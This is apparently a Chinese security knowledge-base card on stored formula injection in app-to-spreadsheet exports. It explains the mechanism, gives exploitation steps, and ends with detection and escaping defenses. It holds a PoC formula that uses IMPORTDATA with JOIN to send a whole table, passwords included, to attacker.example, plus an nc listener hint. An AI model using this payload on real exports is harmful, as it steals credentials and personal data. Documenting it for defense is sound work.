---
id: web-generic-formula-injection-google-sheets-export-importdata-join-oob-exfil
title: 应用导出到某电子表格应用的存储型公式注入：字段里的 IMPORTDATA(CONCAT(URL, JOIN(整表 B3:R18))) + IFERROR 吞错把整张表外带，公式随单元格变更重算形成实时数据流（管理员初始化新密码即被外带）
type: scenario
domain: web
path: web/generic
technique: spreadsheet-app-export-stored-formula-importdata-join-exfil
tags:
- web
- formula-injection
- spreadsheet-app
- importdata
- join
- oob
- data-exfiltration
- spreadsheet
- stored-formula
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1450
  verified_at: '2026-12-21T02:43:47+08:00'
  notes: 已对照原文 content.md 与图片核对：导出到电子表格后 IMPORTDATA(CONCAT(url,JOIN(整表))) 外带、IFERROR 吞错、公式随单元格变更重算形成实时数据流与图 02 外带日志一致；按匿名化先例将标题/别名/正文中的产品名替换为「某电子表格应用」，technique 与 tag 同步改为 spreadsheet-app，id 保留原样；未复跑。
url: /docs/web/generic/web-generic-formula-injection-google-sheets-export-importdata-join-oob-exfil/
draft: false
kb_aliases:
- 某电子表格应用 存储型公式注入
- IMPORTDATA 整表 外带
- JOIN 拼接 单元格 外带
- IFERROR 静默 公式 外带
- 应用导出 电子表格 字段 公式
- 在线办公套件集成 导出 表格 公式注入
- 公式重算 实时 外带
- IMPORTDATA(CONCAT(JOIN))
---

## 一句话结论

应用把用户数据（含攻击者可控的「个人资料描述」字段）导出到某电子表格应用做批量管理时，描述字段里的公式会被该电子表格应用求值：`=IFERROR(IMPORTDATA(CONCAT("http://<attacker>:8000/save/",JOIN(",",B3:B18,C3:C18,…,R3:R18))),"")` 用 JOIN 把整张表 B3–R18（A1–R18 的导出数据）拼成逗号串、CONCAT 接进攻击者 URL，IMPORTDATA 发出 HTTP GET 把整表带出，IFERROR 把错误吞成空串；公式依赖单元格，管理员每改一个单元格（例如给新用户初始化密码）公式就重算一次，攻击者访问日志里便得到持续更新的整表内容（含密码）。

## 原理

- **注入点在「导出→编辑→回传」的批量管理流程**：某在线办公套件集成应用把应用内用户列表导出到云端硬盘的电子表格（每行含名字、姓氏、个人资料描述等字段），管理员在电子表格里编辑后再把文档回传应用做批量用户配置。攻击者把自己的「描述」字段写成 Payload 公式——导出时它被原样写进单元格，电子表格应用把 `=` 开头的文本当公式求值。
- **IMPORTDATA 充当 HTTP 外带通道**：该电子表格应用的 IMPORTDATA 会按参数 URL 去拉 CSV/TSV——URL 完全由公式决定，只要把数据拼进 URL，电子表格应用的云端服务器就会向攻击者主机发 GET（返回内容是不是合法 CSV 并不重要）。
- **JOIN + CONCAT 抓整张表**：`JOIN(",", B3:B18, C3:C18, …, R3:R18)` 把 17 个列范围里所有单元格用 `,` 连成一个长串，`CONCAT("http://<attacker>:8000/save/", …)` 把它接到攻击者 URL 之后，一次请求把 B–R 列、3–18 行的全部数据带出。
- **IFERROR 静默**：`=IFERROR(…, "")` 让 IMPORTDATA 因返回非表格而报的错显示成空串，管理员看不到异常。
- **实时性来自公式重算**：公式结果依赖引用的单元格；管理员每次修改这些单元格（例如批量初始化新用户密码），电子表格应用就重算并再次发请求——文中管理员每编辑 A1–R18 的单元格，攻击者就收到密码和表格其余部分的最新值（外带请求日志里能看到邮箱、姓名与口令字段）。
- **结论**：该电子表格应用对「软件生成的」电子表格没有数据泄露防护，打开这类导出表格同样会执行其中的公式。

## 触发条件

- Web 应用支持把数据「导出到在线电子表格 / 云端硬盘」供批量管理，且某个导出字段可由攻击者控制（个人描述等），导出时不做公式转义（不前置 `'`、不按纯文本写入）。
- 管理员在该电子表格应用中打开（或编辑）该导出表格；被依赖的单元格变化时公式重算。
- 电子表格应用的云端服务器能出站访问攻击者的 HTTP 服务器。

## 利用步骤

1. 找到会进入导出表格且自己可控的字段（如用户描述/个人资料）。
2. 写入公式：`=IFERROR(IMPORTDATA(CONCAT("http://<attacker>:8000/save/",JOIN(",",B3:B18,…,R3:R18))),"")`，范围按导出表格实际列/行调整（可把整张表都列进去）。
3. 等管理员导出/打开表格，电子表格应用求值后攻击者立即收到一次整表快照（URL 路径里是逗号分隔的全部单元格）。
4. 管理员每次编辑该区域单元格（如初始化密码）都会重算 → 攻击者持续收到最新数据；在 HTTP 日志里把 URL 路径解码即得。
5. 拿到口令等敏感字段后回到应用侧做下一步（登入、批量接管等）。

## PoC

```text
=IFERROR(IMPORTDATA(CONCAT("http://attacker.example:8000/save/",JOIN(",",B3:B18,C3:C18,D3:D18,E3:E18,F3:F18,G3:G18,H3:H18,I3:I18,J3:J18,K3:K18,L3:L18,M3:M18,N3:N18,O3:O18,P3:P18,Q3:Q18,R3:R18))),"")
```

```text
# 攻击者侧只需监听并看访问日志（如 nc -lvnp 8000 或任意 HTTP 服务）：
GET /save/%E5%BC%A0%E4%B8%89%2C...%2Csupersecretpassword HTTP/1.1
Host: attacker.example:8000
# 逗号分隔的整表数据随 URL 到达；每次管理员改动单元格会再来一条
```

## 变体与关联

- 变体：把 IMPORTDATA 换成 IMPORTXML / IMPORTFEED / IMPORTHTML / IMAGE 同样成立（都会由电子表格应用的云端服务器发外部请求）；同表多行用 JOIN 或 CONCATENATE 拼接。
- 变体：只需单行时 `CONCATENATE(A2:E2)` 即可；数据太长导致 URL 超限时分段（多次公式/多行各发一条）。
- 关联：`web-generic-csv-formula-injection-google-sheets-import-oob-exfil` 是同一函数面的另一触发方式——「攻击者投递恶意 CSV，受害者导入并追加到工作表」；本卡是「应用导出→管理员在电子表格应用中打开编辑」的存储型触发，且用 JOIN 一次抓整表并靠重算拿到实时流。
- 关联：Excel/LibreOffice 客户端侧的公式注入（导出 Excel/CSV 未转义 → DDE/WEBSERVICE）见 `web-generic-csv-formula-injection-export-rce`、`web-generic-formula-injection-libreoffice-webservice-file-oob-exfil`。
- 边界：该电子表格应用的在线表单评论等直接输入入口，服务会自动给公式前置 `'` 使之不执行；只有经过导出/导入路径写入的单元格才会被当成公式。

## 检测与防御

- **检测**：导出表格/CSV 中出现以 `=`、`+`、`-`、`@` 开头的用户字段；单元格出现 IMPORTDATA/IMPORTXML/IMPORTFEED/IMPORTHTML/IMAGE/WEBSERVICE 等外部取数函数且参数里引用单元格范围（JOIN/CONCAT/CONCATENATE）；电子表格应用出口 IP 访问陌生域名，或目标 URL 路径里出现逗号分隔的大量业务数据；办公套件审计日志中异常导出/共享行为。
- **防御**：导出到 CSV/Excel/在线电子表格时对以公式起始字符开头的字段前置 `'`（或强制按文本写入、加空格/转义）；回传到应用的表格视为不可信输入，重新校验各字段；敏感值（口令等）不要以会被导出的明文形式出现在批量管理表格中；对「软件生成的表格被电子表格应用打开」做用户提示，配合办公套件的数据泄露防护与共享策略。
